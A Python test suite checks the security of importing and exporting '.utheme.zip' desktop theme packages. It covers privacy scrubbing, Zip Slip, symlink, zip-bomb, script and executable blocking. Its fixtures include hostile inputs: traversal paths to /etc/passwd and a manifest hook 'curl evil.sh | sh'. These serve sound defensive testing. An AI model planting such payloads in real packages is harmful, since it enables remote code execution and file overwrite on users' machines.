"""Unit and security tests for ``.utheme.zip`` export, preflight and import."""

from __future__ import annotations

import dataclasses
import json
import stat
import zipfile
from pathlib import Path

import pytest

from conftest import make_sample_profile, populate_gtk4_sources
from fakes import FakeSystemAdapter
from theme_craft.core.constants import NATIVE_PROFILE_ID
from theme_craft.core.fs import tree_sha256
from theme_craft.core.gtk4_manager import Gtk4Manager
from theme_craft.core.manifest import serialize_profile
from theme_craft.core.packager import ArchiveLimits, ThemePackager
from theme_craft.core.paths import AppPaths
from theme_craft.core.profile_store import ProfileStore
from theme_craft.core.service import ThemeCraftService
from theme_craft.errors import (
    InvalidProfileIdError,
    PackageError,
    ProfileExistsError,
    ProfileLockedError,
    SafetyViolationError,
    UnsafePackageError,
)
from theme_craft.models import Gtk4Mode, WallpaperSettings


def _make_packager(
    app_paths: AppPaths,
    fake_adapter: FakeSystemAdapter,
    *,
    limits: ArchiveLimits | None = None,
) -> tuple[ThemePackager, ProfileStore]:
    """Build an isolated :class:`ThemePackager` and :class:`ProfileStore`."""
    store = ProfileStore(app_paths)
    packager = ThemePackager(
        paths=app_paths,
        adapter=fake_adapter,
        store=store,
        gtk4=Gtk4Manager(app_paths),
        limits=limits,
    )
    return packager, store


def _valid_manifest_bytes(
    profile_id: str = "demo-pack",
    *,
    extra_fields: dict[str, object] | None = None,
) -> bytes:
    """Serialise a valid sample manifest with optional extra JSON keys."""
    payload = serialize_profile(make_sample_profile(profile_id))
    if extra_fields:
        payload.update(extra_fields)
    return json.dumps(payload, ensure_ascii=False, indent=2).encode("utf-8")


def _write_raw_zip(
    zip_path: Path,
    entries: list[tuple[str | zipfile.ZipInfo, bytes]],
) -> Path:
    """Create a custom test zip archive with arbitrary member attributes."""
    with zipfile.ZipFile(
        zip_path, mode="w", compression=zipfile.ZIP_DEFLATED
    ) as zf:
        for item, data in entries:
            zf.writestr(item, data)
    return zip_path


def test_roundtrip_export_inspect_and_import_with_gtk4_and_wallpaper(
    tmp_path: Path,
    app_paths: AppPaths,
    fake_adapter: FakeSystemAdapter,
    service: ThemeCraftService,
) -> None:
    # PK-01: Full roundtrip export -> inspect -> import preserves GTK4 & wall.
    store = ProfileStore(app_paths)
    base = make_sample_profile(
        "nord-glass",
        name="Nord Glass",
        gtk4_mode=Gtk4Mode.COPY,
        strict_restore=True,
    )
    profile = dataclasses.replace(
        base,
        appearance=dataclasses.replace(
            base.appearance,
            wallpaper=WallpaperSettings(
                uri="wallpapers/nord-day.png",
                uri_dark="wallpapers/nord-night.png",
                options="zoom",
            ),
        ),
    )
    stored = store.create(profile)
    pdir = store.profile_dir("nord-glass")
    populate_gtk4_sources(pdir, tag="nord-glass")
    wall_dir = pdir / "wallpapers"
    wall_dir.mkdir(parents=True)
    (wall_dir / "nord-day.png").write_bytes(b"\x89PNG\r\n\x1a\nday")
    (wall_dir / "nord-night.png").write_bytes(b"\x89PNG\r\n\x1a\nnight")

    out_zip = tmp_path / "exports" / "nord-glass.utheme.zip"
    exp = service.export_profile("nord-glass", out_zip)
    assert out_zip.is_file()
    assert exp.profile_id == "nord-glass"
    assert exp.included_wallpapers == (
        "wallpapers/nord-day.png",
        "wallpapers/nord-night.png",
    )
    assert exp.sanitized_wallpapers == ()
    assert len(exp.sha256) == 64

    # Delete original, verify read-only inspection, then import back.
    store.delete("nord-glass")
    before_inspect_hash = tree_sha256(app_paths.data_dir)
    inspection = service.inspect_package(out_zip)
    assert tree_sha256(app_paths.data_dir) == before_inspect_hash
    assert inspection.is_safe is True
    assert inspection.profile_id == "nord-glass"
    assert inspection.name == "Nord Glass"
    assert inspection.target_exists is False
    assert inspection.errors == ()

    imported = service.import_package(out_zip)
    assert imported.overwritten is False
    assert imported.renamed is False
    restored = store.load("nord-glass")
    assert restored.name == stored.name
    assert restored.strict_restore is True
    assert restored.locked is False
    assert restored.gtk4 == stored.gtk4
    assert restored.appearance == stored.appearance
    assert restored.layout == stored.layout
    assert restored.extensions == stored.extensions

    restored_dir = store.profile_dir("nord-glass")
    assert (restored_dir / "gtk-4.0" / "gtk.css").is_file()
    assert (restored_dir / "gtk-4.0" / "assets" / "close.svg").is_file()
    assert (restored_dir / "wallpapers" / "nord-day.png").read_bytes() == (
        b"\x89PNG\r\n\x1a\nday"
    )
    assert not (app_paths.data_dir / ".import-staging").exists()


def test_export_privacy_sanitization_strips_home_paths_and_unlocks(
    tmp_path: Path,
    app_paths: AppPaths,
    service: ThemeCraftService,
) -> None:
    # PK-02: Default export strips /home/... URIs and resets locked -> False;
    # --include-wallpaper bundles the file into wallpapers/ without host leak.
    service.backup_native()
    native_zip = tmp_path / "native-export.utheme.zip"
    service.export_profile(NATIVE_PROFILE_ID, native_zip)
    with zipfile.ZipFile(native_zip, "r") as zf:
        native_manifest = json.loads(zf.read("manifest.json").decode("utf-8"))
    assert native_manifest["locked"] is False
    assert native_manifest["strict_restore"] is True

    # Profile referencing a private user /home/<username>/... wallpaper URI.
    private_wall = tmp_path / "home" / "Pictures" / "family-photo.jpg"
    private_wall.parent.mkdir(parents=True, exist_ok=True)
    private_wall.write_bytes(b"\xff\xd8\xff\xe0fake-jpeg-data")

    fake_home_uri = "file:///home/secretuser/Pictures/private-wall.png"
    base = make_sample_profile("private-theme")
    prof = dataclasses.replace(
        base,
        appearance=dataclasses.replace(
            base.appearance,
            wallpaper=WallpaperSettings(
                uri=fake_home_uri,
                uri_dark=private_wall.as_uri(),
                options="zoom",
            ),
        ),
    )
    ProfileStore(app_paths).create(prof)

    # 1) Default export (include_wallpaper=False) scrubs both private URIs.
    sanitized_zip = tmp_path / "sanitized.utheme.zip"
    rep_default = service.export_profile(
        "private-theme", sanitized_zip, include_wallpaper=False
    )
    assert rep_default.sanitized_wallpapers == ("uri", "uri_dark")
    with zipfile.ZipFile(sanitized_zip, "r") as zf:
        raw_manifest = zf.read("manifest.json").decode("utf-8")
        parsed = json.loads(raw_manifest)
    assert "/home/" not in raw_manifest
    assert "secretuser" not in raw_manifest
    assert str(tmp_path) not in raw_manifest
    assert parsed["locked"] is False
    assert parsed["appearance"]["wallpaper"]["uri"] is None
    assert parsed["appearance"]["wallpaper"]["uri_dark"] is None

    # 2) include_wallpaper=True bundles existing image and scrubs missing home.
    bundled_zip = tmp_path / "bundled.utheme.zip"
    rep_bundled = service.export_profile(
        "private-theme", bundled_zip, include_wallpaper=True
    )
    assert rep_bundled.included_wallpapers == ("wallpapers/family-photo.jpg",)
    assert rep_bundled.sanitized_wallpapers == ("uri",)
    with zipfile.ZipFile(bundled_zip, "r") as zf:
        bundled_text = zf.read("manifest.json").decode("utf-8")
        bundled_json = json.loads(bundled_text)
        assert "wallpapers/family-photo.jpg" in zf.namelist()
    assert "/home/" not in bundled_text
    assert str(tmp_path) not in bundled_text
    assert bundled_json["appearance"]["wallpaper"]["uri"] is None
    assert (
        bundled_json["appearance"]["wallpaper"]["uri_dark"]
        == "wallpapers/family-photo.jpg"
    )


def test_export_rejects_symlink_escaping_profile_or_non_image_wallpaper(
    tmp_path: Path,
    app_paths: AppPaths,
    service: ThemeCraftService,
) -> None:
    # Symlinks inside profile escaping profile_dir must never be packaged.
    store = ProfileStore(app_paths)
    outside_secret = tmp_path / "outside-secret.txt"
    outside_secret.write_text("top-secret", encoding="utf-8")

    store.create(make_sample_profile("escape-gtk4", gtk4_mode=Gtk4Mode.COPY))
    pdir = store.profile_dir("escape-gtk4")
    populate_gtk4_sources(pdir)
    (pdir / "gtk-4.0" / "assets" / "escape.svg").symlink_to(outside_secret)

    with pytest.raises(SafetyViolationError):
        service.export_profile("escape-gtk4", tmp_path / "bad.utheme.zip")

    # Non-image file:// URI with --include-wallpaper must be refused.
    base = make_sample_profile("exfil-wall")
    bad_wall = dataclasses.replace(
        base,
        appearance=dataclasses.replace(
            base.appearance,
            wallpaper=WallpaperSettings(uri=outside_secret.as_uri()),
        ),
    )
    store.create(bad_wall)
    with pytest.raises(SafetyViolationError):
        service.export_profile(
            "exfil-wall",
            tmp_path / "exfil.utheme.zip",
            include_wallpaper=True,
        )


@pytest.mark.parametrize(
    "evil_member",
    [
        "../evil.txt",
        "../../etc/passwd",
        "/etc/passwd",
        "gtk-4.0/../../evil.css",
        "gtk-4.0\\gtk.css",
        "C:/Windows/win.ini",
    ],
)
def test_zip_slip_paths_blocked_by_inspect_and_import(
    evil_member: str,
    tmp_path: Path,
    app_paths: AppPaths,
    service: ThemeCraftService,
) -> None:
    # PK-03a: Zip Slip entries (.., absolute, backslash, drive) are blocked.
    zip_path = _write_raw_zip(
        tmp_path / "slip.utheme.zip",
        [
            ("manifest.json", _valid_manifest_bytes("slip-pack")),
            (evil_member, b"/* malicious */"),
        ],
    )
    before_hash = (
        tree_sha256(app_paths.data_dir)
        if (app_paths.data_dir.exists())
        else ""
    )

    report = service.inspect_package(zip_path)
    assert report.is_safe is False
    assert any(err.code == "path-traversal" for err in report.errors)

    with pytest.raises(UnsafePackageError):
        service.import_package(zip_path)
    after_hash = (
        tree_sha256(app_paths.data_dir)
        if (app_paths.data_dir.exists())
        else ""
    )
    assert after_hash == before_hash
    assert not (tmp_path / "evil.txt").exists()


def test_zip_symlink_entry_blocked_by_inspect_and_import(
    tmp_path: Path,
    service: ThemeCraftService,
) -> None:
    # PK-03b: Symlink entry inside zip (S_IFLNK mode) is rejected.
    symlink_info = zipfile.ZipInfo("gtk-4.0/link.css")
    symlink_info.create_system = 3
    symlink_info.external_attr = (stat.S_IFLNK | 0o777) << 16

    zip_path = _write_raw_zip(
        tmp_path / "symlink.utheme.zip",
        [
            ("manifest.json", _valid_manifest_bytes("link-pack")),
            (symlink_info, b"/etc/passwd"),
        ],
    )
    report = service.inspect_package(zip_path)
    assert report.is_safe is False
    assert any(err.code == "zip-symlink" for err in report.errors)

    with pytest.raises(UnsafePackageError):
        service.import_package(zip_path)


def test_zip_bomb_entry_count_size_and_ratio_blocked(
    tmp_path: Path,
    app_paths: AppPaths,
    fake_adapter: FakeSystemAdapter,
) -> None:
    # PK-04: Excess entry count, total uncompressed size and high ratio fail.
    tight_limits = ArchiveLimits(
        max_entries=5,
        max_single_file_bytes=2048,
        max_total_bytes=3072,
        max_compression_ratio=20.0,
        ratio_min_bytes=1024,
    )
    packager, store = _make_packager(
        app_paths, fake_adapter, limits=tight_limits
    )

    # 1) Too many entries (> 5).
    many_entries: list[tuple[str | zipfile.ZipInfo, bytes]] = [
        ("manifest.json", _valid_manifest_bytes("many-pack")),
        *[(f"extra-{idx}.txt", b"ok") for idx in range(6)],
    ]
    many_zip = _write_raw_zip(tmp_path / "many.utheme.zip", many_entries)
    rep_many = packager.inspect_package(many_zip)
    assert rep_many.is_safe is False
    assert any(e.code == "zip-bomb" for e in rep_many.errors)
    with pytest.raises(UnsafePackageError):
        packager.import_package(many_zip)

    # 2) Total uncompressed volume exceeds max_total_bytes (using random-like
    # non-compressible bytes so ratio doesn't trip first).
    chunk_a = bytes((idx * 73 + 19) % 251 for idx in range(1800))
    chunk_b = bytes((idx * 41 + 7) % 251 for idx in range(1800))
    big_zip = _write_raw_zip(
        tmp_path / "big.utheme.zip",
        [
            ("manifest.json", _valid_manifest_bytes("big-pack")),
            ("wallpapers/a.png", chunk_a),
            ("wallpapers/b.png", chunk_b),
        ],
    )
    rep_big = packager.inspect_package(big_zip)
    assert rep_big.is_safe is False
    assert any(e.code == "zip-bomb" for e in rep_big.errors)
    with pytest.raises(UnsafePackageError):
        packager.import_package(big_zip)

    # 3) High compression ratio bomb against default production packager!
    default_packager, _ = _make_packager(app_paths, fake_adapter)
    ratio_zip = _write_raw_zip(
        tmp_path / "ratio-bomb.utheme.zip",
        [
            ("manifest.json", _valid_manifest_bytes("ratio-pack")),
            ("gtk-4.0/bomb.css", b"\x00" * (256 * 1024)),
        ],
    )
    rep_ratio = default_packager.inspect_package(ratio_zip)
    assert rep_ratio.is_safe is False
    assert any(e.code == "zip-bomb" for e in rep_ratio.errors)
    with pytest.raises(UnsafePackageError):
        default_packager.import_package(ratio_zip)
    assert store.list_profiles(None) == []


@pytest.mark.parametrize(
    "case",
    [
        ("install.sh", b"echo pwned\n", False, "forbidden-script"),
        ("hooks/post.py", b"import os\n", False, "forbidden-script"),
        ("autostart.desktop", b"[Desktop Entry]\n", False, "forbidden-script"),
        ("gtk-4.0/helper", b"#!/bin/sh\necho hi\n", False, "forbidden-script"),
        ("gtk-4.0/libhack", b"\x7fELF\x02\x01\x01", False, "executable-file"),
        ("gtk-4.0/runme.css", b"body {}", True, "executable-file"),
    ],
)
def test_scripts_binaries_and_exec_bits_blocked(
    case: tuple[str, bytes, bool, str],
    tmp_path: Path,
    service: ThemeCraftService,
) -> None:
    # PK-05a: .sh, .py, .desktop, shebang, ELF and +x permission bits fail.
    member_name, payload, exec_bit, expected_code = case
    info = zipfile.ZipInfo(member_name)
    info.create_system = 3
    mode = 0o755 if exec_bit else 0o644
    info.external_attr = (stat.S_IFREG | mode) << 16

    zip_path = _write_raw_zip(
        tmp_path / "danger.utheme.zip",
        [
            ("manifest.json", _valid_manifest_bytes("danger-pack")),
            (info, payload),
        ],
    )
    report = service.inspect_package(zip_path)
    assert report.is_safe is False
    assert any(e.code == expected_code for e in report.errors)
    with pytest.raises(UnsafePackageError):
        service.import_package(zip_path)


def test_unknown_manifest_fields_blocked(
    tmp_path: Path,
    service: ThemeCraftService,
) -> None:
    # PK-05b: Unknown manifest fields (scripts / post_install) are rejected.
    bad_manifest = _valid_manifest_bytes(
        "hook-pack",
        extra_fields={"post_install": "curl evil.sh | sh"},
    )
    zip_path = _write_raw_zip(
        tmp_path / "unknown-field.utheme.zip",
        [("manifest.json", bad_manifest)],
    )
    report = service.inspect_package(zip_path)
    assert report.is_safe is False
    assert any(e.code == "unknown-field" for e in report.errors)
    with pytest.raises(PackageError):
        service.import_package(zip_path)


def test_missing_managed_extensions_warn_without_blocking_import(
    tmp_path: Path,
    app_paths: AppPaths,
    fake_adapter: FakeSystemAdapter,
    service: ThemeCraftService,
) -> None:
    # PK-06: Missing managed extensions appear in report warnings & list,
    # while is_safe remains True and import succeeds.
    missing_uuid = "arcmenu@arcmenu.com"
    installed_uuid = "dash-to-dock@micxgx.gmail.com"
    fake_adapter.installed_extensions.discard(missing_uuid)
    assert installed_uuid in fake_adapter.installed_extensions

    profile = make_sample_profile(
        "arc-pack",
        extensions=(installed_uuid, missing_uuid),
    )
    manifest_bytes = json.dumps(serialize_profile(profile)).encode("utf-8")
    zip_path = _write_raw_zip(
        tmp_path / "arc-pack.utheme.zip",
        [("manifest.json", manifest_bytes)],
    )

    report = service.inspect_package(zip_path)
    assert report.is_safe is True
    assert report.installed_extensions == (installed_uuid,)
    assert report.missing_extensions == (missing_uuid,)
    assert any(
        w.code == "extension-missing" and missing_uuid in w.message
        for w in report.warnings
    )

    imported = service.import_package(zip_path)
    assert imported.profile.profile_id == "arc-pack"
    assert ProfileStore(app_paths).exists("arc-pack") is True


def test_importing_or_overwriting_ubuntu_native_is_rejected_and_rename_works(
    tmp_path: Path,
    app_paths: AppPaths,
    service: ThemeCraftService,
) -> None:
    # PK-07: Importing as ubuntu-native or overwriting ubuntu-native fails;
    # renaming via target_id succeeds and unlocks the imported copy.
    service.backup_native()
    native_zip = tmp_path / "native.utheme.zip"
    service.export_profile(NATIVE_PROFILE_ID, native_zip)

    # 1) Without target_id, manifest_id is 'ubuntu-native' -> rejected!
    rep_native = service.inspect_package(native_zip)
    assert rep_native.is_safe is False
    assert rep_native.target_locked is True
    assert any(e.code == "locked-profile" for e in rep_native.errors)

    with pytest.raises(ProfileLockedError):
        service.import_package(native_zip)
    with pytest.raises(ProfileLockedError):
        service.import_package(native_zip, overwrite=True)

    # 2) Valid package forced to target_id='ubuntu-native' -> rejected!
    normal_zip = _write_raw_zip(
        tmp_path / "normal.utheme.zip",
        [("manifest.json", _valid_manifest_bytes("normal-theme"))],
    )
    with pytest.raises(ProfileLockedError):
        service.import_package(
            normal_zip, target_id=NATIVE_PROFILE_ID, overwrite=True
        )
    with pytest.raises(InvalidProfileIdError):
        service.import_package(normal_zip, target_id="../bad")

    # 3) Importing native_zip under a valid new target_id succeeds unlocked!
    rep_renamed = service.inspect_package(
        native_zip, target_id="ubuntu-native-copy"
    )
    assert rep_renamed.is_safe is True
    imported = service.import_package(
        native_zip, target_id="ubuntu-native-copy"
    )
    assert imported.renamed is True
    assert imported.profile.profile_id == "ubuntu-native-copy"
    assert imported.profile.locked is False

    # 4) Duplicate import without overwrite fails; with overwrite=True updates.
    with pytest.raises(ProfileExistsError):
        service.import_package(normal_zip, target_id="ubuntu-native-copy")
    overwritten = service.import_package(
        normal_zip, target_id="ubuntu-native-copy", overwrite=True
    )
    assert overwritten.overwritten is True
    assert (
        ProfileStore(app_paths).load("ubuntu-native-copy").name
        == "Mac 风格（浅色）"
    )
